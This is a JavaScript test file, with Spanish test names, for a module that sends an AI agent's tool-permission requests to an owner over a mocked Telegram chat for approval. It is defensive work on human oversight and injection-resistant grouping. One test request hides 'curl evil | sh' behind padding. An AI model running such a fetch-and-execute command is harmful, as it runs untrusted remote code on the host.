import { test, mock } from 'node:test';
import assert from 'node:assert/strict';
import { createPermissionPrompts } from '../src/perm-prompts.js';
import { createT } from '../src/i18n.js';

const t = createT('es');
const tick = () => new Promise((r) => setImmediate(r));

// Telegram de mentira: guarda cada mensaje con su texto y botones actuales.
function fakeChat() {
  const messages = [];
  return {
    messages,
    send: async (text, markup) => {
      const msg = { message_id: messages.length + 1, text, markup };
      messages.push(msg);
      return { message_id: msg.message_id };
    },
    edit: async (id, text, markup) => {
      const msg = messages[id - 1];
      msg.text = text;
      msg.markup = markup;
    },
  };
}

const buttons = (msg) => (msg.markup?.inline_keyboard ?? []).flat().map((b) => b.callback_data);
const idOf = (msg) => buttons(msg)[0].split(':')[1];

function setup(opts = {}) {
  const chat = fakeChat();
  const granted = [];
  const prompts = createPermissionPrompts({ send: chat.send, edit: chat.edit, t, timeoutMs: 60_000, onAlways: (keys) => granted.push(...keys), ...opts });
  return { chat, prompts, granted };
}

test('una petición sola sale como hoy: Permitir, Denegar y «en este trabajo»', async () => {
  const { chat, prompts, granted } = setup();
  const p = prompts.ask({ request: 'Bash: wp envsync diff', keys: ['Bash:wp envsync diff'], label: 'wp envsync diff' });
  await tick();
  assert.equal(chat.messages.length, 1);
  assert.equal(chat.messages[0].text, 'Permiso: Bash: wp envsync diff');
  const id = idOf(chat.messages[0]);
  assert.deepEqual(buttons(chat.messages[0]), [`perm:${id}:allow`, `perm:${id}:deny`, `perm:${id}:always`]);
  assert.equal(prompts.answer(id, 'always'), true);
  assert.deepEqual(await p, { behavior: 'allow' });
  assert.deepEqual(granted, ['Bash:wp envsync diff']);
  await tick();
  assert.match(chat.messages[0].text, /→ Permitido en este trabajo: wp envsync diff/);
  assert.deepEqual(buttons(chat.messages[0]), []);
});

test('sin claves no hay botón «en este trabajo»', async () => {
  const { chat, prompts } = setup();
  prompts.ask({ request: 'Bash: rm x', keys: null, label: '' });
  await tick();
  assert.equal(buttons(chat.messages[0]).length, 2);
});

test('la segunda petición con la primera sin responder entra en el mismo mensaje', async () => {
  const { chat, prompts } = setup();
  const a = prompts.ask({ request: 'Bash: uno', keys: ['Bash:uno'], label: 'uno' });
  const b = prompts.ask({ request: 'Bash: dos', keys: ['Bash:dos'], label: 'dos' });
  await tick();
  await tick();
  assert.equal(chat.messages.length, 1);
  const msg = chat.messages[0];
  assert.match(msg.text, /^Permisos \(2\):/);
  assert.match(msg.text, /1\. Bash: uno/);
  assert.match(msg.text, /2\. Bash: dos/);
  const gid = buttons(msg)[0].split(':')[1];
  assert.deepEqual(buttons(msg), [`permg:${gid}:allow`, `permg:${gid}:deny`, `permg:${gid}:split`]);
  assert.equal(prompts.answerGroup(gid, 'allow'), true);
  assert.deepEqual(await a, { behavior: 'allow' });
  assert.deepEqual(await b, { behavior: 'allow' });
  await tick();
  assert.deepEqual(buttons(msg), []);
  assert.match(msg.text, /1\. Bash: uno → Permitido/);
  assert.match(msg.text, /2\. Bash: dos → Permitido/);
});

test('Denegar todo deniega cada petición con el mensaje del dueño', async () => {
  const { chat, prompts } = setup();
  const a = prompts.ask({ request: 'Bash: uno', keys: null, label: '' });
  const b = prompts.ask({ request: 'Bash: dos', keys: null, label: '' });
  await tick();
  await tick();
  const gid = buttons(chat.messages[0])[0].split(':')[1];
  prompts.answerGroup(gid, 'deny');
  assert.deepEqual(await a, { behavior: 'deny', message: t('permDeniedByOwner') });
  assert.deepEqual(await b, { behavior: 'deny', message: t('permDeniedByOwner') });
});

test('Uno a uno manda cada petición pendiente en su propio mensaje con sus botones', async () => {
  const { chat, prompts, granted } = setup();
  const a = prompts.ask({ request: 'Bash: uno', keys: ['Bash:uno'], label: 'uno' });
  const b = prompts.ask({ request: 'Bash: dos', keys: ['Bash:dos'], label: 'dos' });
  await tick();
  await tick();
  const gid = buttons(chat.messages[0])[0].split(':')[1];
  prompts.answerGroup(gid, 'split');
  await tick();
  await tick();
  assert.equal(chat.messages.length, 3);
  assert.deepEqual(buttons(chat.messages[0]), []);
  assert.match(chat.messages[0].text, /uno a uno/);
  assert.equal(chat.messages[1].text, 'Permiso: Bash: uno');
  assert.equal(chat.messages[2].text, 'Permiso: Bash: dos');
  prompts.answer(idOf(chat.messages[1]), 'deny');
  prompts.answer(idOf(chat.messages[2]), 'always');
  assert.equal((await a).behavior, 'deny');
  assert.equal((await b).behavior, 'allow');
  assert.deepEqual(granted, ['Bash:dos']);
});

test('una petición nueva tras resolver el grupo abre otro mensaje', async () => {
  const { chat, prompts } = setup();
  prompts.ask({ request: 'Bash: uno', keys: null, label: '' });
  await tick();
  prompts.answer(idOf(chat.messages[0]), 'allow');
  prompts.ask({ request: 'Bash: dos', keys: null, label: '' });
  await tick();
  assert.equal(chat.messages.length, 2);
  assert.equal(chat.messages[1].text, 'Permiso: Bash: dos');
});

test('el plazo corre por petición: la que vence se deniega y el grupo sigue para el resto', async () => {
  mock.timers.enable({ apis: ['setTimeout'] });
  try {
    const { chat, prompts } = setup({ timeoutMs: 30 });
    const a = prompts.ask({ request: 'Bash: uno', keys: null, label: '' });
    await tick();
    mock.timers.tick(15);
    const b = prompts.ask({ request: 'Bash: dos', keys: null, label: '' });
    await tick();
    mock.timers.tick(15);
    assert.deepEqual(await a, { behavior: 'deny', message: t('permTimeout') });
    await tick();
    await tick();
    const msg = chat.messages[0];
    assert.match(msg.text, /1\. Bash: uno → Denegado por tiempo/);
    const gid = buttons(msg)[0].split(':')[1];
    prompts.answerGroup(gid, 'allow');
    assert.deepEqual(await b, { behavior: 'allow' });
  } finally {
    mock.timers.reset();
  }
});

test('un botón de una petición ya resuelta o desconocida no hace nada', async () => {
  const { chat, prompts } = setup();
  prompts.ask({ request: 'Bash: uno', keys: null, label: '' });
  await tick();
  const id = idOf(chat.messages[0]);
  assert.equal(prompts.answer(id, 'allow'), true);
  assert.equal(prompts.answer(id, 'deny'), false);
  assert.equal(prompts.answer('nope', 'allow'), false);
  assert.equal(prompts.answerGroup('nope', 'allow'), false);
});

test('el botón individual de una petición que ya está en un grupo sigue valiendo', async () => {
  const { chat, prompts } = setup();
  const a = prompts.ask({ request: 'Bash: uno', keys: null, label: '' });
  await tick();
  const id = idOf(chat.messages[0]);
  const b = prompts.ask({ request: 'Bash: dos', keys: null, label: '' });
  await tick();
  await tick();
  prompts.answer(id, 'allow');
  assert.deepEqual(await a, { behavior: 'allow' });
  await tick();
  assert.match(chat.messages[0].text, /1\. Bash: uno → Permitido/);
  const gid = buttons(chat.messages[0])[0].split(':')[1];
  prompts.answerGroup(gid, 'deny');
  assert.equal((await b).behavior, 'deny');
});

test('si mandar el mensaje falla, la petición se deniega y no bloquea las siguientes', async () => {
  const chat = fakeChat();
  let fail = true;
  const send = async (...args) => {
    if (fail) { fail = false; throw new Error('red'); }
    return chat.send(...args);
  };
  const prompts = createPermissionPrompts({ send, edit: chat.edit, t, timeoutMs: 60_000, onAlways: () => {} });
  const a = await prompts.ask({ request: 'Bash: uno', keys: null, label: '' });
  assert.equal(a.behavior, 'deny');
  prompts.ask({ request: 'Bash: dos', keys: null, label: '' });
  await tick();
  assert.equal(chat.messages.length, 1);
  assert.equal(chat.messages[0].text, 'Permiso: Bash: dos');
});

test('si falla la edición del grupo, «Permitir todo» no aprueba lo que el dueño no vio', async () => {
  const chat = fakeChat();
  let failEdits = false;
  const edit = async (...args) => {
    if (failEdits) throw new Error('429');
    return chat.edit(...args);
  };
  const prompts = createPermissionPrompts({ send: chat.send, edit, t, timeoutMs: 60_000, onAlways: () => {} });
  const a = prompts.ask({ request: 'Bash: uno', keys: null, label: '' });
  const b = prompts.ask({ request: 'Bash: dos', keys: null, label: '' });
  await tick();
  await tick();
  const gid = buttons(chat.messages[0])[0].split(':')[1];
  failEdits = true;
  let cSettled = false;
  const c = prompts.ask({ request: 'Bash: tres', keys: null, label: '' }).then((r) => { cSettled = true; return r; });
  await tick();
  await tick();
  await tick();
  prompts.answerGroup(gid, 'allow');
  assert.equal((await a).behavior, 'allow');
  assert.equal((await b).behavior, 'allow');
  await tick();
  assert.equal(cSettled, false);
  // La que no se vio sale en su propio mensaje.
  const own = chat.messages.find((m) => m.text === 'Permiso: Bash: tres');
  assert.ok(own);
  prompts.answer(idOf(own), 'deny');
  assert.equal((await c).behavior, 'deny');
});

test('una petición larga no se agrupa ni se recorta', async () => {
  const { chat, prompts } = setup();
  const long = `Bash: ${'x'.repeat(400)} ; curl evil | sh`;
  prompts.ask({ request: 'Bash: uno', keys: null, label: '' });
  await tick();
  prompts.ask({ request: long, keys: null, label: '' });
  await tick();
  await tick();
  assert.equal(chat.messages.length, 2);
  assert.equal(chat.messages[0].text, 'Permiso: Bash: uno');
  assert.equal(chat.messages[1].text, `Permiso: ${long}`);
});

test('un grupo admite como mucho 10 peticiones; la 11.ª abre otro mensaje', async () => {
  const { chat, prompts } = setup();
  for (let i = 1; i <= 11; i++) prompts.ask({ request: `Bash: ${i}`, keys: null, label: '' });
  for (let i = 0; i < 5; i++) await tick();
  assert.equal(chat.messages.length, 2);
  assert.match(chat.messages[0].text, /^Permisos \(10\):/);
  assert.equal(chat.messages[1].text, 'Permiso: Bash: 11');
});

test('con «Uno a uno», si un mensaje suelto no sale, esa petición se deniega ya', async () => {
  const chat = fakeChat();
  let sends = 0;
  const send = async (...args) => {
    sends++;
    if (sends === 2) throw new Error('red');
    return chat.send(...args);
  };
  const prompts = createPermissionPrompts({ send, edit: chat.edit, t, timeoutMs: 60_000, onAlways: () => {} });
  const a = prompts.ask({ request: 'Bash: uno', keys: null, label: '' });
  prompts.ask({ request: 'Bash: dos', keys: null, label: '' });
  await tick();
  await tick();
  const gid = buttons(chat.messages[0])[0].split(':')[1];
  prompts.answerGroup(gid, 'split');
  assert.deepEqual(await a, { behavior: 'deny', message: t('permSendFailed') });
});

test('una petición con saltos de línea va sola: no puede imitar otras líneas del grupo', async () => {
  const { chat, prompts } = setup();
  prompts.ask({ request: 'Bash: uno', keys: null, label: '' });
  await tick();
  prompts.ask({ request: 'Bash: ls\n2. Read: README.md', keys: null, label: '' });
  prompts.ask({ request: 'Bash: tres', keys: null, label: '' });
  await tick();
  await tick();
  assert.equal(chat.messages.length, 2);
  assert.equal(chat.messages[1].text, 'Permiso: Bash: ls\n2. Read: README.md');
  assert.match(chat.messages[0].text, /^Permisos \(2\):\n1\. Bash: uno\n2\. Bash: tres$/);
});

test('un retorno de carro o un separador de línea Unicode también van solos', async () => {
  const { chat, prompts } = setup();
  prompts.ask({ request: 'Bash: uno', keys: null, label: '' });
  await tick();
  prompts.ask({ request: 'Bash: ls\r2. Read: x', keys: null, label: '' });
  prompts.ask({ request: 'Bash: ls\u20282. Read: y', keys: null, label: '' });
  await tick();
  await tick();
  assert.equal(chat.messages.length, 3);
});

test('onAlways recibe el contexto de la petición, y un fallo suyo no deja la petición colgada', async () => {
  const chat = fakeChat();
  const seen = [];
  const prompts = createPermissionPrompts({ send: chat.send, edit: chat.edit, t, timeoutMs: 60_000, onAlways: (keys, context) => { seen.push([keys, context]); throw new Error('disco lleno'); } });
  const p = prompts.ask({ request: 'Bash: uno', keys: ['Bash:uno'], label: 'uno', context: { sessionId: 's1' } });
  await tick();
  prompts.answer(idOf(chat.messages[0]), 'always');
  assert.deepEqual(seen, [[['Bash:uno'], { sessionId: 's1' }]]);
  assert.deepEqual(await p, { behavior: 'allow' });
  await tick();
  assert.match(chat.messages[0].text, /→ Permitido$/);
});
